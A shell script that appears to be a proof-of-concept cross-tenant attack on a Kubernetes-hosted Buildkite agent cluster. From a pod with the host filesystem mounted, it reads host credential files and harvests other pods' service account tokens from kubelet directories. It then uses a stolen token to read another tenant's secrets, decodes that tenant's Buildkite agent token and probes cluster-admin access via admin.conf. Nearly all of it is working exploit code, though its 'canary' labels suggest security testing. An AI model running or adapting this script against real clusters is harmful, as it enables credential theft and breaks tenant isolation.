set +e
RUN_ID=20261208T142622Z
echo XT_BEGIN RUN_ID=$RUN_ID
echo POD_HOSTNAME=$(hostname)
echo SELF_NS=$(cat /var/run/secrets/kubernetes.io/serviceaccount/namespace)
echo SELF_SA=$(kubectl auth whoami -o jsonpath='{.status.userInfo.username}' 2>/dev/null)
echo PIDNS_SELF=$(readlink /proc/self/ns/pid)
echo PIDNS_PID1=$(readlink /proc/1/ns/pid)
if [ "$(readlink /proc/self/ns/pid)" = "$(readlink /proc/1/ns/pid)" ]; then echo HOSTPID_VISIBLE=1; else echo HOSTPID_VISIBLE=0; fi
echo HOST_HOSTNAME_VIA_PROC=$(cat /host/etc/hostname 2>/dev/null)
echo HOST_PASSWD_FIRST=$(head -1 /host/etc/passwd 2>/dev/null)
echo "--- control: org-B controller SA read of org-C namespace (expect 403) ---"
kubectl get secret c-tenant-secret -n buildkite-c -o name 2>&1 | sed 's/^/CONTROLLER_CROSSNS: /'
kubectl get secret agent-stack-k8s-secrets -n buildkite-c -o name 2>&1 | sed 's/^/CONTROLLER_CROSSNS2: /'
echo "--- kubelet projected token scan ---"
echo KUBELET_POD_DIRS=$(ls /host/var/lib/kubelet/pods 2>/dev/null | wc -l)
found=0
for f in /host/var/lib/kubelet/pods/*/volumes/kubernetes.io~projected/kube-api-access-*/token; do
  [ -f "$f" ] || continue
  payload=$(cut -d. -f2 "$f" | tr '_-' '/+')
  plen=$(printf %s "$payload" | wc -c)
  rem=$((plen % 4))
  [ "$rem" = 2 ] && payload="$payload=="
  [ "$rem" = 3 ] && payload="$payload="
  claims=$(printf '%s' "$payload" | base64 -d 2>/dev/null)
  sub=$(printf '%s' "$claims" | jq -r '.sub // empty' 2>/dev/null)
  ns=$(printf '%s' "$claims" | jq -r '."kubernetes.io".namespace // empty' 2>/dev/null)
  echo "TOKEN sub=$sub ns=$ns"
  if [ "$sub" = "system:serviceaccount:buildkite-c:agent-stack-k8s-controller" ]; then
    cp "$f" /tmp/c.token
    found=1
  fi
done
echo XTENANT_TOKEN_FOUND=$found
if [ "$found" = 1 ]; then
  echo "--- org-C namespace read with stolen org-C controller SA token ---"
  kubectl --token="$(cat /tmp/c.token)" --server=https://kubernetes.default.svc --insecure-skip-tls-verify get secret c-tenant-secret -n buildkite-c -o json > /tmp/c-canary.json 2>/tmp/c-canary.err
  echo C_CANARY_ERR=$(cat /tmp/c-canary.err)
  echo C_TENANT_CANARY=$(kubectl --token="$(cat /tmp/c.token)" --server=https://kubernetes.default.svc --insecure-skip-tls-verify get secret c-tenant-secret -n buildkite-c -o jsonpath='{.data.C_TENANT_SECRET}' 2>/dev/null | base64 -d)
  echo C_STOLEN_TOKEN_PODS=$(kubectl --token="$(cat /tmp/c.token)" --server=https://kubernetes.default.svc --insecure-skip-tls-verify get pods -n buildkite-c -o name 2>/dev/null | wc -l)
  kubectl --token="$(cat /tmp/c.token)" --server=https://kubernetes.default.svc --insecure-skip-tls-verify get secret agent-stack-k8s-secrets -n buildkite-c -o json > /tmp/c-agent.json 2>/dev/null
  jq -r '.data.BUILDKITE_AGENT_TOKEN' /tmp/c-agent.json | base64 -d > /tmp/c-agent-token
  chmod 600 /tmp/c-agent-token
  echo C_AGENT_TOKEN_BYTES=$(wc -c < /tmp/c-agent-token)
  echo C_AGENT_TOKEN_PREFIX=$(cut -c1-5 /tmp/c-agent-token)
  echo C_AGENT_TOKEN_SHA=$(sha256sum /tmp/c-agent-token | cut -d' ' -f1)
  echo "--- org-C agent token identity (Buildkite agent API) ---"
  curl -sS -H "Authorization: Token $(cat /tmp/c-agent-token)" https://agent.buildkite.com/v3/token -o /tmp/c-tokeninfo.json 2>/dev/null
  jq -c '{token_type:.token_type,organization_slug:.organization_slug,cluster_name:.cluster_name}' /tmp/c-tokeninfo.json
fi
echo "--- admin.conf cluster-admin reach ---"
kubectl --kubeconfig /host/etc/kubernetes/admin.conf --server=https://kubernetes.default.svc --insecure-skip-tls-verify get secrets -A --no-headers 2>/tmp/admin.err | wc -l | sed 's/^/ADMIN_SECRET_COUNT=/'
echo ADMIN_ERR=$(head -c 200 /tmp/admin.err)
echo "--- operator-side kubeconfig list (from host fs only) ---"
ls /host/etc/kubernetes/ | sed 's/^/HOST_K8S_FILE: /'
echo XT_DONE RUN_ID=$RUN_ID
